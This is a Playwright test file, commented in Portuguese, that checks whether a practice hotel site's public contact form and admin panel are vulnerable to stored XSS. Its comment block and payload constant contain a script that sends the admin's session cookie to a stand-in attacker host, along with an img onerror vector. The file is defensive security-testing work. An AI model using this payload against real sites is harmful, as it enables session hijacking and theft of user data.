import { test, expect } from '@playwright/test';
import { ContactPage } from '../../src/pages/ContactPage';
import { LoginPage } from '../../src/pages/LoginPage';
import { ADMIN, str } from '../../src/helpers/test-data';

/**
 * Suite: UI — Segurança do Formulário de Contacto (XSS Stored)
 *
 * Contexto: O formulário de contacto do Shady Meadows (automationintesting.online)
 * é público — qualquer visitante pode submeter mensagens sem autenticação.
 * Essas mensagens são lidas pelo administrador no painel /admin.
 *
 * Superfície de ataque: input anónimo → armazenamento → renderização em contexto autenticado.
 * Este é o cenário de Stored XSS mais perigoso: o atacante nunca precisa de estar
 * presente quando o payload executa — executa na sessão do admin.
 *
 * TC-EDGE-005: XSS Stored — exfiltração de cookies da sessão admin
 */
test.describe('UI — Contact Form Security (XSS Stored)', () => {
  // ─── TC-EDGE-005 ──────────────────────────────────────────────────────────

  /**
   * 🎯 OBJETIVO: Verificar se um payload XSS submetido anonimamente no formulário
   *    de contacto é sanitizado antes de ser armazenado e antes de ser renderizado
   *    no painel de administração.
   *    Testa o ciclo completo: submissão anónima → armazenamento → renderização admin.
   *
   * ⚠️ RISCO DE NEGÓCIO: O formulário de contacto é público e não requer autenticação.
   *    Se o campo `message` não sanitizar HTML, um atacante submete:
   *      <script>
   *        document.location='https://attacker.com/steal?s='+btoa(document.cookie)
   *      </script>
   *    Quando o administrador abre a mensagem no painel (/admin):
   *    (1) O cookie de sessão (token de autenticação) é exfiltrado para o servidor externo.
   *    (2) O atacante faz session hijacking: acesso total ao sistema de reservas
   *        sem precisar de credenciais — cria, cancela e consulta reservas de hóspedes.
   *    (3) Em hotéis com POS integrado: possível acesso a dados de cartão armazenados.
   *    (4) Para um banco ou ERP: comprometimento total do backoffice a partir de um
   *        formulário público — violação grave de PCI-DSS e GDPR.
   *    Impacto reputacional: um ataque bem-sucedido é noticiável e gera multa regulatória.
   *
   * 🛠️ TÉCNICA DE QA APLICADA: Stored XSS (Cross-Site Scripting Persistente),
   *    OWASP Top 10 A03:2021 — Injection.
   *    Fase 1: verifica ausência de execução no momento de submissão (cliente).
   *    Fase 2: verifica ausência de execução quando o admin abre o painel (contexto privilegiado).
   *    Indicadores monitorados: dialog events (alert/confirm), mutação do document.title,
   *    e presença de tags <script> não escapadas no HTML renderizado.
   */
  test('TC-EDGE-005 — XSS stored: payload anónimo executa em sessão autenticada do admin?', async ({
    page,
  }, testInfo) => {
    testInfo.setTimeout(90_000); // site externo pode ser lento
    // ── Monitorização de execução XSS ─────────────────────────────────────
    let xssExecuted = false;
    const xssLog: string[] = [];

    // Indicador 1: qualquer dialog (alert/confirm/prompt) gerado por script
    page.on('dialog', async (dialog) => {
      xssExecuted = true;
      xssLog.push(`DIALOG detectado: "${dialog.message()}"`);
      await dialog.dismiss();
    });

    // Payload real de exfiltração — dois vetores combinados:
    // Vetor A: tag <script> clássica (testa se scripts inline são permitidos)
    // Vetor B: onerror em <img> com src inválida (bypassa alguns filtros de script)
    const XSS_PAYLOAD =
      `<script>` +
      `document.title='XSS_EXEC';` +
      `document.location='https://attacker.example.com/steal?s='+btoa(document.cookie)` +
      `</script>` +
      `<img src=x onerror="document.title='XSS_IMG_EXEC'">`;

    // Padding para atingir o mínimo de 20 chars do campo message
    const MESSAGE_COM_XSS = XSS_PAYLOAD + ' ' + str(30);

    // ── FASE 1: Submissão anónima ─────────────────────────────────────────
    const contactPage = new ContactPage(page);

    // Navega e aguarda o formulário de contacto estar visível (abaixo do fold)
    await page.goto('https://automationintesting.online', { waitUntil: 'load', timeout: 60_000 });
    await page.evaluate(() => window.scrollTo(0, document.body.scrollHeight));
    await page.waitForSelector('[data-testid="ContactName"]', { state: 'visible', timeout: 30_000 });

    await contactPage.fillForm({
      name: 'Attacker Anonymous',
      email: 'attacker@malicious.example.com',
      phone: '12345678901',
      subject: 'Feedback urgente sobre o quarto',
      message: MESSAGE_COM_XSS,
    });

    await contactPage.submit();

    // Fase 1 — Asserção A: nenhum dialog de XSS durante a submissão
    expect(
      xssExecuted,
      `XSS executou no momento de submissão do formulário. Log: ${JSON.stringify(xssLog)}`,
    ).toBe(false);

    // Fase 1 — Asserção B: título da página não foi modificado pelo payload
    const titleAposSubmissao = await page.title();
    expect(
      titleAposSubmissao,
      `document.title alterado para '${titleAposSubmissao}' — XSS via onerror executou`,
    ).not.toMatch(/XSS_EXEC|XSS_IMG_EXEC/);

    // Fase 1 — Asserção C: HTML da página não contém tag <script> literal não escapada
    const htmlAposSubmissao = await page.content();
    expect(
      htmlAposSubmissao,
      'Página de submissão renderiza <script> não escapado (XSS refletido)',
    ).not.toContain('<script>document.title=');

    // ── FASE 2: Admin abre o painel — contexto de sessão privilegiada ─────
    const loginPage = new LoginPage(page);
    await loginPage.goto();
    await loginPage.login(ADMIN.username, ADMIN.password);
    await loginPage.expectDashboardVisible();

    // Aguarda carregamento completo do dashboard (onde as mensagens são listadas)
    await page.waitForLoadState('networkidle', { timeout: 10_000 }).catch(() => {
      // networkidle pode não disparar em SPAs — continua mesmo assim
    });

    // Tenta navegar para a secção de mensagens se existir link
    const messagesLink = page.getByRole('link', { name: /messages|inbox|contacto/i });
    const temSecaoMensagens = await messagesLink.isVisible({ timeout: 4_000 }).catch(() => false);
    if (temSecaoMensagens) {
      await messagesLink.click();
      await page.waitForLoadState('domcontentloaded');
    }

    // Fase 2 — Asserção A: XSS não executou quando admin abriu o painel
    expect(
      xssExecuted,
      `[TC-EDGE-005 BUG] XSS EXECUTOU no painel do admin! ` +
        `O payload submetido anonimamente renderizou no contexto autenticado. ` +
        `Log: ${JSON.stringify(xssLog)}. ` +
        `Risco: exfiltração do cookie de sessão do administrador para servidor externo.`,
    ).toBe(false);

    // Fase 2 — Asserção B: título do admin não foi alterado pelo XSS
    const titleNoAdmin = await page.title();
    expect(
      titleNoAdmin,
      `[TC-EDGE-005 BUG] document.title='${titleNoAdmin}' — XSS via onerror executou no painel admin`,
    ).not.toMatch(/XSS_EXEC|XSS_IMG_EXEC/);

    // Fase 2 — Asserção C: HTML do painel admin não contém script literal
    const htmlAdmin = await page.content();
    expect(
      htmlAdmin,
      '[TC-EDGE-005 BUG] Painel admin renderiza <script> não escapado (Stored XSS confirmado)',
    ).not.toContain('<script>document.title=');

    // Se todas as asserções passaram: a aplicação sanitiza corretamente o input
    // e o XSS stored não é executável nesta superfície de ataque
  });
});
